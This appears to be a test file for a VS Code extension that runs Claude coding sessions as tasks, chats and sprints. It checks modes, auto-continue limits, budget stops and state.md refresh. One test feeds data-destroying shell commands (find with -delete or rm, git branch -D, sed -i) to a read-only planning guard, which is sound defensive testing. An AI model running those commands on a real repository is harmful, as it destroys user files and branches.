  assert.equal(r.lineGuard()('Write', { file_path: path.join(root, '.justcode', 'state.md') }), undefined);
  r.dispose();
});

test('F8: a chat runs in its own mode and a plan in default, whatever the last task left', async () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const a = store.addTask({ title: 'A', mode: 'acceptEdits', where: 'direct' });
    const c = store.addTask({ title: 'Chat', mode: 'default', chat: true, where: 'direct' });
    await r.run(a.id); await settle();
    const s = st.started[0].s;
    assert.equal(s.mode, 'acceptEdits');
    st.turn(s); await settle();
    await r.run(c.id, 'hi'); await settle();
    assert.equal(s.mode, 'default');
    st.turn(s); await settle();
    store.updateTask(a.id, { status: 'todo' });
    await r.run(a.id); await settle(); st.turn(s); await settle();
    await r.startPlanner('plan', []); await settle();
    assert.equal(s.mode, 'default');
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('F9: an open session past the rollover size starts fresh on the next message', async () => {
  const { line, made } = await lineFor();
  line.send({ kind: 'chat', id: 'C' }, '[CHAT]\na');
  await tick();
  made[0].context = 90_000;
  made[0].turn();
  await tick();
  line.send({ kind: 'chat', id: 'C' }, '[CHAT]\nb');
  await tick();
  assert.equal(made.length, 2);
  assert.equal(made[0].killed, true);
  assert.notEqual(made[1].id, made[0].id);
  assert.match(made[1].firsts[0], /^# Project state[\s\S]*\[CHAT\]\nb$/);
});

test('F10: a second message to a chat that is still waiting is kept', async () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const a = store.addTask({ title: 'A', mode: 'auto', where: 'direct' });
    const c = store.addTask({ title: 'Chat', mode: 'auto', chat: true, where: 'direct' });
    await r.run(a.id); await settle();
    await r.run(c.id, 'one'); await settle();
    await r.say(c.id, 'two'); await settle();
    st.turn(st.started[0].s); await settle();
    st.turn(st.started[0].s); await settle();
    assert.deepEqual(st.sent.map((x: any) => x.text), ['[CHAT]\none', '[CHAT]\ntwo']);
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('F11: closing the project session during the feature end stops it; nothing more is sent', async () => {
  const { store, r, st, sp } = await endSetup('node -e "process.exit(0)"', true);
  try {
    const done = r.maybeEndFeature(sp.id);
    await settle(40);
    assert.equal(lineTexts(st).length, 1);
    r.line.kill();
    await done;
    await settle(20);
    assert.equal(lineTexts(st).length, 1, 'no review or state turn after the session closed');
    assert.equal(store.sprint(sp.id)!.endState, 'fail');
    assert.match(store.sprint(sp.id)!.endNote ?? '', /closed/);
  } finally { st.restore(); r.dispose(); }
});

test('F12: planning refuses read-looking commands that write (find -delete, sed -i, git branch -D)', async () => {
  const { root } = repo();
  const r = runner(new Store(root), [], leanSettings);
  (r.line as any).cur = { kind: 'plan' };
  const g = r.lineGuard();
  for (const c of ['find . -name x -delete', 'find . -exec rm {} ;', 'sed -n 1p -i a.txt', 'git branch -D main', 'git diff --output=x']) assert.match(g('Bash', { command: c }) ?? '', /read-only/, c);
  assert.equal(g('Bash', { command: 'find src -name "*.ts"' }), undefined);
  r.dispose();
});

// ---- phase 2: Direct by default ----

test('featureEnd off: Run all adds no Claude call and refreshes state.md', async () => {
  const { root } = repo();
  const S = await import('../state');
  fs.mkdirSync(path.join(root, '.justcode'), { recursive: true });
  fs.writeFileSync(S.stateFile(root), '# Project state\n\n## What this is\nMine.\n\n## Commands\n- test: node -e "process.exit(0)"\n\n## Next\n(none)\n');
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const a = store.addTask({ title: 'Only task', mode: 'auto', where: 'direct' });
    r.runAll([a.id]); await settle();
    fs.writeFileSync(path.join(root, 'x.txt'), 'x');
    st.turn(st.started[0].s); await settle(60);
    assert.equal(store.task(a.id)!.status, 'done');
    assert.equal(lineTexts(st).length, 1, 'only the task itself');
    const md = fs.readFileSync(S.stateFile(root), 'utf8');
    assert.match(md, /## Done recently\n- Only task/);
    assert.match(md, /## What this is\nMine\./);
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('refreshState keeps hand-written sections', async () => {
  const S = await import('../state');
  const { root } = repo();
  fs.mkdirSync(path.join(root, '.justcode'), { recursive: true });
  fs.writeFileSync(S.stateFile(root), '# Project state\n\n## What this is\nHand.\n\n## Key places\n- src/: code\n\n## Next\n- old\n');
  const store = new Store(root);
  store.addTask({ title: 'New next', mode: 'auto' });
  S.refreshState(root, store.data);
  const md = fs.readFileSync(S.stateFile(root), 'utf8');
  assert.match(md, /Hand\./); assert.match(md, /- src\/: code/);
  assert.match(md, /## Next\n- New next/); assert.doesNotMatch(md, /- old/);
});

test('checkFeature runs tests and one review on demand', async () => {
  const { store, r, st, sp } = await endSetup('node -e "process.exit(0)"');
  try {
    const base = r.d.settings; r.d.settings = () => ({ ...base(), featureEnd: 'off' });
    const done = r.checkFeature(sp.id);
    await settle(40);
    assert.match(lineTexts(st)[0] ?? '', /Review the whole feature/);
    st.turn(st.started[0].s, '```review\npass\n```'); await settle(40);
    st.turn(st.started[0].s, 'updated'); await done;
    assert.equal(store.sprint(sp.id)!.endState, 'pass');
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('a planned sprint makes folder tasks grouped in the sprint', () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings);
  r.plannerOthers = []; r.plannerTargets = [];
  r.applyProposals([{ title: 'A', kind: 'add', apply: true, sprint: 'Shop' }, { title: 'B', kind: 'add', apply: true, sprint: 'Shop' }], [], 'sprint');
  const ts = store.data.tasks.filter(t => !t.archived);
  assert.equal(ts.length, 2);
  assert.ok(ts.every(t => t.where === 'direct' && t.sprintId), JSON.stringify(ts.map(t => [t.where, t.sprintId])));
  r.dispose();
});

test('an unstarted old task with no where runs in the project folder', async () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const sp = store.addSprint('Old');
    const t = store.addTask({ title: 'Old sprint task', mode: 'auto', sprintId: sp.id });
    await r.run(t.id); await settle();
    assert.equal(store.task(t.id)!.where, 'direct');
    assert.equal(store.task(t.id)!.worktree, undefined);
    assert.equal(st.started.length, 1);
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

const failTurn = (s: any, extra: Record<string, unknown> = {}) => { s.state = 'idle'; s.ev.emit('turn', { ok: false, text: '', error: 'Claude stopped: overloaded', sessionId: s.o.sessionId, ...extra }); };

test('a task that stops on an error continues by itself twice, then needs you', async () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const a = store.addTask({ title: 'A', mode: 'auto', where: 'direct' });
    await r.run(a.id); await settle();
    const s = st.started[0].s;
    failTurn(s); await settle(100);
    failTurn(s); await settle(100);
    failTurn(s); await settle(100);
    const cont = st.sent.filter((x: any) => /Continue the task exactly where you stopped/.test(x.text));
    assert.equal(cont.length, 2);
    assert.match(store.task(a.id)!.error ?? '', /needs you/);
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('a usage limit does not auto-continue', async () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const a = store.addTask({ title: 'A', mode: 'auto', where: 'direct' });
    await r.run(a.id); await settle();
    failTurn(st.started[0].s, { limit: true }); await settle(40);
    assert.equal(st.sent.length, 0);
    assert.equal(store.task(a.id)!.limited, true);
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('Stop is never auto-continued', async () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const a = store.addTask({ title: 'A', mode: 'auto', where: 'direct' });
    await r.run(a.id); await settle();
    r.stop(a.id);
    failTurn(st.started[0].s, { error: 'Interrupted by the user' }); await settle(40);
    assert.equal(st.sent.length, 0);
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('Direct by default: sprint and unset tasks run in the project folder; only an explicit branch is isolated', async () => {
  const { resolveWhere } = await import('../store');
  assert.equal(resolveWhere({ remote: true }), 'branch', 'phone tasks stay isolated (phone safety)');
  assert.equal(resolveWhere({ sprintId: 's' }), 'direct');
  assert.equal(resolveWhere({ setting: 'auto', sprintId: 's' }), 'direct');
  assert.equal(resolveWhere({ where: 'branch' }), 'branch');
  const composer = fs.readFileSync(path.join(__dirname, '..', '..', 'media', 'composer.js'), 'utf8');
  assert.match(composer, /▶ Run now/);
  assert.doesNotMatch(composer, /⚡ Quick/);
  assert.match(composer, /Isolated \(costly/);
});

test('a pasted claude.ai link is still saved and named in the task message', async () => {
  const A = await import('../artifacts');
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  const saved: string[] = [];
  // Stands in for the interactive save (artifact-terminal.ts): the link becomes a source with a saved copy.
  r.d.saveSources = async (text: string) => {
    saved.push(text);
    for (const s of A.addLinkSources(root, text)) {
      const dir = path.join(A.sourceCopy(root, s.id), 'project');
      fs.mkdirSync(dir, { recursive: true });
      fs.writeFileSync(path.join(dir, 'canvas.json'), '{}');
      fs.writeFileSync(path.join(dir, 'Home.dc.html'), '<div></div>');
    }
  };
  try {
    const t = store.addTask({ title: 'Build the screens', description: 'Design: https://claude.ai/artifact/abc-123', mode: 'auto', where: 'direct' });
    await r.run(t.id); await settle();
    assert.equal(saved.length, 1);
    assert.match(saved[0], /https:\/\/claude\.ai\/artifact\/abc-123/);
    const src = A.loadSources(root)[0];
    assert.ok(src && A.hasCopy(root, src), 'the link was saved as a source with a copy');
    assert.equal(st.started.length, 1);
    const first = st.started[0].first!;
    assert.match(first, new RegExp(`\\[TASK ${t.id}\\]`));
    assert.ok(first.includes(A.sourceCopy(root, src.id)), 'the message names the saved copy');
    assert.match(first, /build every screen/i);
    assert.doesNotMatch(first, /Fix to match|design-capture|one task per screen/);
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('an old fixdesign task runs as a plain task', async () => {
  const { root } = repo();
  fs.mkdirSync(path.join(root, '.justcode'), { recursive: true });
  fs.writeFileSync(path.join(root, '.justcode', 'board.json'), JSON.stringify({ sprints: [], tasks: [
    { id: 'old1', title: 'Set up Fix to match', mode: 'auto', where: 'direct', status: 'todo', init: 'fixdesign', sources: ['d1'], created: 1 },
    { id: 'old2', title: 'Match the design styles', mode: 'auto', where: 'direct', status: 'todo', designFix: 1, output: 'artifact', artifactUrl: 'https://claude.ai/artifact/x', publishing: true, created: 2 },
  ] }));
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    assert.equal(store.data.tasks.length, 2);
    const a: any = store.task('old1'), b: any = store.task('old2');
    assert.equal(a.init, undefined);
    for (const k of ['designFix', 'output', 'artifactUrl', 'publishing']) assert.equal(b[k], undefined, k);
    await r.run('old1'); await settle();
    assert.equal(st.started.length, 1);
    assert.match(st.started[0].first!, /\[TASK old1\]/);
    assert.doesNotMatch(st.started[0].first!, /Fix the UI to match/);
    st.turn(st.started[0].s); await settle(60);
    assert.equal(store.task('old1')!.status, 'review');
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('the project setup task runs in the project session and fills state.md', async () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const t = store.addTask({ title: 'Set up this project for Claude', mode: 'auto', where: 'direct', init: true });
    await r.run(t.id); await settle();
    assert.equal(st.started.length, 1);
    assert.match(st.started[0].first!, new RegExp(`\\[TASK ${t.id}\\]`));
    assert.match(st.started[0].first!, /state\.md/);
    st.turn(st.started[0].s); await settle();
    assert.equal(store.task(t.id)!.status, 'done');
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('overview handles an empty board', async () => {
  const { overview } = await import('../report');
  const o = overview({ tasks: [], sprints: [] });
  assert.deepEqual(o.sprints, []);
  assert.equal(o.loose.total, 0); assert.equal(o.loose.pct, 0);
  assert.equal(o.total, 0); assert.deepEqual(o.timeline, []);
});

test('overview percent and cost per sprint, timeline newest first', async () => {
  const { overview } = await import('../report');
  const T = (o: any): any => ({ mode: 'auto', created: 1, status: 'todo', ...o });
  const board: any = { sprints: [{ id: 's1', name: 'Shop', goal: 'sell', endState: 'pass', endNote: 'test pass' }], tasks: [
    T({ id: 'a', title: 'A', sprintId: 's1', status: 'done', costUsd: 0.5, doneAt: 10 }),
    T({ id: 'b', title: 'B', sprintId: 's1', status: 'done', costUsd: 0.25, doneAt: 20 }),
    T({ id: 'c', title: 'C', sprintId: 's1', costUsd: 0.25 }),
    T({ id: 'd', title: 'D', status: 'done', costUsd: 1, doneAt: 5 }),
    T({ id: 'e', title: 'Chat', chat: true, costUsd: 9 }) ] };
  const o = overview(board, '# Project state\n## Next\n- C');
  assert.equal(o.sprints[0].name, 'Shop'); assert.equal(o.sprints[0].done, 2); assert.equal(o.sprints[0].total, 3); assert.equal(o.sprints[0].pct, 67);
  assert.equal(o.sprints[0].cost, 1); assert.equal(o.sprints[0].endState, 'pass');
  assert.equal(o.loose.done, 1); assert.equal(o.loose.pct, 100);
  assert.deepEqual(o.timeline.map(x => x.title), ['B', 'A', 'D']);
  assert.equal(o.total, 11);
  assert.match(o.state, /## Next/);
  const board_js = fs.readFileSync(path.join(__dirname, '..', '..', 'media', 'board.js'), 'utf8');
  assert.match(board_js, /📊 Overview/);
  const phone = fs.readFileSync(path.join(__dirname, '..', '..', 'src', 'phonepage.ts'), 'utf8');
  assert.match(phone, / is done/); assert.match(phone, / needs you/);
});

test('settings: Direct choices first, isolated-only ones grouped, dead ones gone', () => {
  const d = fs.readFileSync(path.join(__dirname, '..', '..', 'media', 'dialogs.js'), 'utf8');
  assert.match(d, /field\('featureEnd'/);
  assert.match(d, /'Isolated tasks only'/);
  assert.doesNotMatch(d, /field\('(plannerEffort|freshSessionTokens)'/);
  const pkg = JSON.parse(fs.readFileSync(path.join(__dirname, '..', '..', 'package.json'), 'utf8'));
  const conf = [pkg.contributes.configuration].flat().reduce((o: any, c: any) => ({ ...o, ...c.properties }), {});
  assert.equal(conf['justCode.plannerEffort'], undefined);
});

// ---- phase 2 final review findings ----

test('R1: a task added from the phone page stays isolated', () => {
  const src = fs.readFileSync(path.join(__dirname, '..', '..', 'src', 'phonehost.ts'), 'utf8');
  assert.match(src, /addTask\(\{ title: String\(m\.title\)\.trim\(\), where: resolveWhere\(\{ remote: true \}\)/);
});

test('R2: Stop step (interrupt) is never auto-continued', async () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const a = store.addTask({ title: 'A', mode: 'auto', where: 'direct' });
    await r.run(a.id); await settle();
    await r.interrupt(a.id);
    failTurn(st.started[0].s, { error: 'error_during_execution' }); await settle(100);
    assert.equal(st.sent.length, 0);
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('R3: a usage-limit error is never auto-continued', async () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const a = store.addTask({ title: 'A', mode: 'auto', where: 'direct' });
    await r.run(a.id); await settle();
    failTurn(st.started[0].s, { error: "Claude AI usage limit reached|1796000000" }); await settle(100);
    assert.equal(st.sent.length, 0);
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('R4: a task over its budget is stopped, not auto-continued', async () => {
  const { root } = repo();
  const store = new Store(root), r = runner(store, [], leanSettings), st = stubSessions();
  try {
    const a = store.addTask({ title: 'A', mode: 'auto', where: 'direct' });
    await r.run(a.id); await settle();
    failTurn(st.started[0].s, { costUsd: 99 }); await settle(100);
    assert.equal(st.sent.length, 0);
    assert.match(store.task(a.id)!.error ?? '', /Budget reached/);
  } finally { st.restore(); r.line.kill(); r.dispose(); }
});

test('R5: refreshState never cuts a long state.md, keeps $ in titles, and does not duplicate a reworded heading', async () => {
  const S = await import('../state');
  const { root } = repo();
  fs.mkdirSync(path.join(root, '.justcode'), { recursive: true });
  const long = 'x'.repeat(20_000);
  fs.writeFileSync(S.stateFile(root), `# Project state\r\n\r\n## What this is\r\n${long}\r\n\r\n## Done recently (last 10)\r\n- old\r\n`);
  const store = new Store(root);
  const t = store.addTask({ title: 'Price $$ fix', mode: 'auto' }); store.updateTask(t.id, { status: 'done', doneAt: 5 });
  S.refreshState(root, store.data); S.refreshState(root, store.data);
  const md = fs.readFileSync(S.stateFile(root), 'utf8');
  assert.ok(md.includes(long), 'nothing cut');
  assert.match(md, /- Price \$\$ fix/);
  assert.equal((md.match(/## Done recently/g) ?? []).length, 1);
  assert.match(md, /\n\n## Next/);
});
